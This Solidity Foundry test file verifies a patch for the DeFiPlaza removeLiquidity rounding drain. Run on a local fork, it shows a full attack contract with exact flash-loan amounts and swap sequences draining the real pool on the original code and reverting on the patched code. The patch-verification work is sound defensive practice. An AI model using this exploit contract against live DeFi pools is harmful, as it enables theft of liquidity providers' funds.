// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the DeFiPlaza (Jul 2024) removeLiquidity rounding drain.
//
// The fix (patch/fix.diff): removeLiquidity() rounds the two truncating `>> 192` steps of
// F_ = (1-R)^16 up instead of down (lines 320 and 322). F_ can then never be 0, so a
// single-sided withdrawal always leaves part of the output token in the pool and never
// pays more than the (1 - (1-R)^16) formula allows. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-07-DeFiPlaza_exp --match-path test/DeFiPlaza_patch.sol -vv

interface IDeFiPlazaPool is IERC20 {
    function swap(address inputToken, address outputToken, uint256 inputAmount, uint256 minOutputAmount)
        external
        payable
        returns (uint256 outputAmount);
    function addLiquidity(address inputToken, uint256 inputAmount, uint256 minLP)
        external
        payable
        returns (uint256 actualLP);
    function addMultiple(address[] calldata tokens, uint256[] calldata maxAmounts)
        external
        payable
        returns (uint256 actualLP);
    function removeLiquidity(uint256 LPamount, address outputToken, uint256 minOutputAmount)
        external
        returns (uint256 actualOutput);
}

IDeFiPlazaPool constant DEFI = IDeFiPlazaPool(0xE68c1d72340aEeFe5Be76eDa63AE2f4bc7514110);
IERC20 constant DFP2 = IERC20(0x2F57430a6ceDA85a67121757785877b4a71b8E6D);
IERC20 constant YFI = IERC20(0x0bc529c00C6401aEF6D220BE8C6Ea1667F6Ad93e);
IERC20 constant Matic = IERC20(0x7D1AfA7B718fb893dB30A3aBc0Cfc608AaCfeBB0);
IERC20 constant SUSHI = IERC20(0x6B3595068778DD592e39A122f4f5a5cF09C90fE2);
IERC20 constant eXRD = IERC20(0x6468e79A80C0eaB0F9A2B574c8d5bC374Af59414);
IERC20 constant CVX = IERC20(0x4e3FBD56CD56c3e72c1403e103b45Db9da5B9D2B);
IERC20 constant MKR = IERC20(0x9f8F72aA9304c8B593d555F12eF6589cC3A579A2);
IERC20 constant Spell = IERC20(0x090185f2135308BaD17527004364eBcC2D37e5F6);
IERC20 constant AAVEtoken = IERC20(0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9);
IERC20 constant WBTC = IERC20(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
IUSDT constant LINK = IUSDT(0x514910771AF9Ca656af840dff83E8264EcF986CA);
IERC20 constant COMP = IERC20(0xc00e94Cb662C3520282E6f5717214004A7f26888);
IERC20 constant CRV = IERC20(0xD533a949740bb3306d119CC777fa900bA034cd52);
IERC20 constant USDC_ = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
WETH9 constant WETH_ = WETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IUSDT constant USDT_ = IUSDT(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20 constant DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
IAaveFlashloan constant AAVE = IAaveFlashloan(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
IBalancerVault constant Balancer = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);

/// The DeFiHackLabs attack from test/DeFiPlaza_exp.sol (testExploit -> receiveFlashLoan ->
/// executeOperation), moved into its own contract so it can run against both versions.
contract DeFiPlazaAttacker {
    function run() external payable {
        approveAll();
        uint256[] memory amount = new uint256[](9);
        address[] memory token = new address[](9);
        token[0] = address(WBTC);
        token[1] = address(LINK);
        token[2] = address(DAI);
        token[3] = address(AAVEtoken);
        token[4] = address(MKR);
        token[5] = address(USDC_);
        token[6] = address(WETH_);
        token[7] = address(CRV);
        token[8] = address(USDT_);
        amount[0] = 3_453_558_744;
        amount[1] = 11_703_486_364_971_912_026_396;
        amount[2] = 1_579_853_285_099_364_323_842_974;
        amount[3] = 626_870_781_897_849_610_814_425;
        amount[4] = 160_573_001_420_344_730_080;
        amount[5] = 5_082_037_851_392;
        amount[6] = 34_546_473_222_602_105_572_392;
        amount[7] = 3_901_990_478_262_973_511_258;
        amount[8] = 3_721_449_521_913;
        Balancer.flashLoan(address(this), token, amount, abi.encode(1, address(this)));
    }

    function receiveFlashLoan(IERC20[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        address[] memory assets = new address[](6);
        assets[0] = address(WBTC);
        assets[1] = address(LINK);
        assets[2] = address(DAI);
        assets[3] = address(MKR);
        assets[4] = address(CRV);
        assets[5] = address(USDT_);
        uint256[] memory amounts = new uint256[](6);
        amounts[0] = 5_781_711_628;
        amounts[1] = 418_582_543_975_397_474_624_769;
        amounts[2] = 3_503_975_614_905_139_135_512_778;
        amounts[3] = 2_280_638_770_110_776_934_873;
        amounts[4] = 1_044_246_667_915_305_492_650_602;
        amounts[5] = 1_396_680_406_245;
        uint256[] memory interestRateModes = new uint256[](6);
        interestRateModes[0] = 2;
        interestRateModes[1] = 2;
        interestRateModes[2] = 2;
        interestRateModes[3] = 0;
        interestRateModes[4] = 0;
        interestRateModes[5] = 2;
        AAVE.flashLoan(address(this), assets, amounts, interestRateModes, address(this), bytes(""), 0);

        AAVE.repay(address(WBTC), 5_781_711_628, 2, address(this));
        AAVE.repay(address(LINK), 418_582_543_975_397_474_624_769, 2, address(this));
        AAVE.repay(address(DAI), 3_503_975_614_905_139_135_512_778, 2, address(this));
        AAVE.repay(address(USDT_), 1_396_680_406_245, 2, address(this));
        AAVE.withdraw(address(AAVEtoken), 626_870_781_897_849_610_814_425, address(this));

        WBTC.transfer(address(Balancer), 3_453_558_744);
        LINK.transfer(address(Balancer), 11_703_486_364_971_912_026_396);
        DAI.transfer(address(Balancer), 1_579_853_285_099_364_323_842_974);
        AAVEtoken.transfer(address(Balancer), 626_870_781_897_849_610_814_425);
        MKR.transfer(address(Balancer), 160_573_001_420_344_730_080);
        USDC_.transfer(address(Balancer), 5_082_037_851_392);
        WETH_.transfer(address(Balancer), 34_546_473_222_602_105_572_392);
        CRV.transfer(address(Balancer), 3_901_990_478_262_973_511_258);
        USDT_.transfer(address(Balancer), 3_721_449_521_913);
    }

    function executeOperation(address[] calldata, uint256[] calldata, uint256[] calldata, address, bytes calldata)
        external
        returns (bool)
    {
        DEFI.swap(address(USDT_), address(COMP), 256_581_711_438, 0);
        DEFI.swap(address(WBTC), address(DFP2), 462_981_892, 0);
        DEFI.swap(address(USDC_), address(eXRD), 254_772_346_112, 0);
        DEFI.swap(address(MKR), address(SUSHI), 122_382_648_177_021_930_433, 0);
        DEFI.swap(address(DAI), address(CVX), 254_862_134_828_721_809_308_072, 0);
        DEFI.swap(address(LINK), address(Matic), 21_571_067_484_081_842_602_565, 0);

        DEFI.swap{value: 86 ether}(address(0), address(Spell), 86 ether, 0);
        DEFI.swap{value: 1727 ether}(address(0), address(YFI), 1727 ether, 0);

        address[] memory tokens = _tokens();
        uint256[] memory amounts = new uint256[](16);
        amounts[0] = 32_732 ether;
        for (uint256 i = 1; i < 16; i++) {
            amounts[i] = 88_888_888 ether;
        }
        amounts[3] = 87 * 1e8;
        DEFI.addMultiple{value: 32_732 ether}(tokens, amounts);
        uint256 amount = DEFI.balanceOf(address(this));
        DEFI.removeLiquidity(amount, address(0), 0);

        DEFI.swap{value: 1}(address(0), address(Spell), 1, 0);
        DEFI.swap(address(Spell), address(YFI), 1, 0);
        DEFI.swap(address(YFI), address(WBTC), 1, 0);
        DEFI.swap(address(WBTC), address(DFP2), 1, 0);
        DEFI.swap(address(DFP2), address(CVX), 1, 0);
        DEFI.swap(address(CVX), address(LINK), 1, 0);
        DEFI.swap(address(LINK), address(eXRD), 1, 0);
        DEFI.swap(address(eXRD), address(DAI), 1, 0);
        DEFI.swap(address(DAI), address(SUSHI), 1, 0);
        DEFI.swap(address(SUSHI), address(Matic), 1, 0);
        DEFI.swap(address(Matic), address(MKR), 1, 0);
        DEFI.swap(address(MKR), address(USDC_), 1, 0);
        DEFI.swap(address(USDC_), address(COMP), 1, 0);
        DEFI.swap(address(COMP), address(CRV), 1, 0);
        DEFI.swap(address(CRV), address(USDT_), 1, 0);
        AAVE.supply(address(AAVEtoken), 626_870_781_897_849_610_814_425, address(this), 0);
        return true;
    }

    function approveAll() internal {
        address[16] memory t = [
            address(SUSHI), address(COMP), address(CRV), address(LINK), address(Spell), address(CVX),
            address(eXRD), address(WBTC), address(Matic), address(MKR), address(YFI), address(DFP2),
            address(USDT_), address(USDC_), address(DAI), address(AAVEtoken)
        ];
        for (uint256 i = 0; i < 15; i++) {
            if (t[i] == address(USDT_) || t[i] == address(LINK)) IUSDT(t[i]).approve(address(DEFI), type(uint256).max);
            else IERC20(t[i]).approve(address(DEFI), type(uint256).max);
        }
        CRV.approve(address(AAVE), type(uint256).max);
        LINK.approve(address(AAVE), type(uint256).max);
        AAVEtoken.approve(address(AAVE), type(uint256).max);
        WBTC.approve(address(AAVE), type(uint256).max);
        MKR.approve(address(AAVE), type(uint256).max);
        USDT_.approve(address(AAVE), type(uint256).max);
        DAI.approve(address(AAVE), type(uint256).max);
    }

    receive() external payable {}
}

function _tokens() pure returns (address[] memory tokens) {
    tokens = new address[](16);
    tokens[0] = address(0);
    tokens[1] = address(Spell);
    tokens[2] = address(YFI);
    tokens[3] = address(WBTC);
    tokens[4] = address(DFP2);
    tokens[5] = address(CVX);
    tokens[6] = address(LINK);
    tokens[7] = address(eXRD);
    tokens[8] = address(DAI);
    tokens[9] = address(SUSHI);
    tokens[10] = address(Matic);
    tokens[11] = address(MKR);
    tokens[12] = address(USDC_);
    tokens[13] = address(COMP);
    tokens[14] = address(CRV);
    tokens[15] = address(USDT_);
}

contract DeFiPlazaPatchTest is Test {
    // Foundry pre-funds the original PoC's test contract with ETH; the attacker spends
    // ~34,545 ETH (86 + 1727 in setup swaps, 32,732 into addMultiple).
    uint256 constant SEED = 40_000 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe68c1d72340aeefe5be76eda63ae2f4bc7514110.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_240_538);
        vm.label(address(DEFI), "DeFiPlaza");
    }

    function _applyPatch() internal {
        vm.etch(address(DEFI), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The pool's 16 reserves (index 0 = ETH), in the order of _tokens().
    function _reserves() internal view returns (uint256[16] memory r) {
        address[] memory t = _tokens();
        r[0] = address(DEFI).balance;
        for (uint256 i = 1; i < 16; i++) {
            r[i] = IERC20(t[i]).balanceOf(address(DEFI));
        }
    }

    function _newAttacker() internal returns (DeFiPlazaAttacker attacker) {
        attacker = new DeFiPlazaAttacker();
        vm.deal(address(this), SEED);
    }

    /// Control: on the original code the attack walks the pool's whole basket out.
    function test_vulnerable_exploitDrainsPool() public {
        uint256[16] memory before = _reserves();
        DeFiPlazaAttacker attacker = _newAttacker();
        attacker.run{value: SEED}();
        uint256[16] memory afterR = _reserves();

        emit log_named_decimal_uint("vulnerable: pool SPELL before", before[1], 18);
        emit log_named_decimal_uint("vulnerable: pool SPELL after", afterR[1], 18);
        emit log_named_decimal_uint("vulnerable: pool DAI before", before[8], 18);
        emit log_named_decimal_uint("vulnerable: pool DAI after", afterR[8], 18);
        emit log_named_decimal_uint("vulnerable: attacker SPELL", Spell.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker DAI", DAI.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH (seed 40,000)", address(attacker).balance, 18);

        assertGt(Spell.balanceOf(address(attacker)), 24_000_000 ether, "attacker takes the pool's SPELL");
        assertGt(DAI.balanceOf(address(attacker)), 13_000 ether, "attacker takes the pool's DAI");
        assertLt(afterR[1], before[1] / 100, "pool SPELL drained");
        assertLt(afterR[8], before[8] / 100, "pool DAI drained");
    }

    /// Patched: the same attack reverts; every reserve of the pool is unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256[16] memory before = _reserves();
        DeFiPlazaAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("DFP: No deal"));
        attacker.run{value: SEED}();
        uint256[16] memory afterR = _reserves();

        emit log_named_decimal_uint("patched: pool SPELL before", before[1], 18);
        emit log_named_decimal_uint("patched: pool SPELL after", afterR[1], 18);
        emit log_named_decimal_uint("patched: pool ETH after", afterR[0], 18);
        for (uint256 i = 0; i < 16; i++) {
            assertEq(afterR[i], before[i], "pool reserve unchanged");
        }
        assertEq(Spell.balanceOf(address(attacker)), 0, "attacker gets no SPELL");
        assertEq(address(attacker).balance, 0, "attacker keeps no ETH");
    }

    /// Patched, isolated root cause: burning > 15/16 of the LP supply for ETH. The original
    /// code rounds (1-R)^16 to 0 and pays out the WHOLE ETH balance; the patched code leaves
    /// a reserve, so swap() is never priced against an empty input reserve.
    function test_patched_bigWithdrawalNeverEmptiesReserve() public {
        address whale = makeAddr("whale");
        uint256 lp = DEFI.totalSupply() * 20; // R = 20/21 > 15/16
        deal(address(DEFI), whale, lp, true);
        uint256 snap = vm.snapshotState();

        vm.prank(whale);
        uint256 outOrig = DEFI.removeLiquidity(lp, address(0), 0);
        uint256 leftOrig = address(DEFI).balance;
        emit log_named_decimal_uint("original: ETH paid out", outOrig, 18);
        emit log_named_uint("original: ETH left in pool (wei)", leftOrig);
        assertEq(leftOrig, 0, "original code empties the ETH reserve");

        vm.revertToState(snap);
        _applyPatch();
        uint256 poolBefore = address(DEFI).balance;
        vm.prank(whale);
        uint256 outPatched = DEFI.removeLiquidity(lp, address(0), 0);
        uint256 leftPatched = address(DEFI).balance;
        emit log_named_decimal_uint("patched: ETH paid out", outPatched, 18);
        emit log_named_uint("patched: ETH left in pool (wei)", leftPatched);
        assertGt(leftPatched, 0, "patched code leaves an ETH reserve");
        assertEq(outPatched + leftPatched, poolBefore);
        assertLt(outPatched, outOrig, "patched payout is never larger");
    }

    /// Patched: an honest LP flow still works and pays the same as before up to rounding.
    function test_patched_honestAddAndRemoveLiquidity() public {
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);

        uint256 snap = vm.snapshotState();
        (uint256 lpOrig, uint256 ethOrig, uint256 daiOrig) = _honestFlow(alice);

        vm.revertToState(snap);
        _applyPatch();
        (uint256 lpPatched, uint256 ethPatched, uint256 daiPatched) = _honestFlow(alice);

        emit log_named_decimal_uint("LP minted for 1 ETH", lpPatched, 18);
        emit log_named_decimal_uint("original: ETH back for half the LP", ethOrig, 18);
        emit log_named_decimal_uint("patched:  ETH back for half the LP", ethPatched, 18);
        emit log_named_decimal_uint("original: DAI back for the other half", daiOrig, 18);
        emit log_named_decimal_uint("patched:  DAI back for the other half", daiPatched, 18);

        assertEq(lpPatched, lpOrig, "addLiquidity is unchanged");
        assertGt(ethPatched, 0);
        assertGt(daiPatched, 0);
        // Rounding up F_ can only lower the payout, by a negligible amount.
        assertLe(ethPatched, ethOrig);
        assertLe(daiPatched, daiOrig);
        assertApproxEqRel(ethPatched, ethOrig, 1e6, "ETH payout equal up to 1e-12");
        assertApproxEqRel(daiPatched, daiOrig, 1e6, "DAI payout equal up to 1e-12");
    }

    function _honestFlow(address alice) internal returns (uint256 lp, uint256 ethOut, uint256 daiOut) {
        vm.startPrank(alice);
        lp = DEFI.addLiquidity{value: 1 ether}(address(0), 1 ether, 0);
        assertEq(DEFI.balanceOf(alice), lp);
        ethOut = DEFI.removeLiquidity(lp / 2, address(0), 0);
        daiOut = DEFI.removeLiquidity(lp - lp / 2, address(DAI), 0);
        vm.stopPrank();
        assertEq(DEFI.balanceOf(alice), 0);
        assertEq(DAI.balanceOf(alice), daiOut);
    }
}
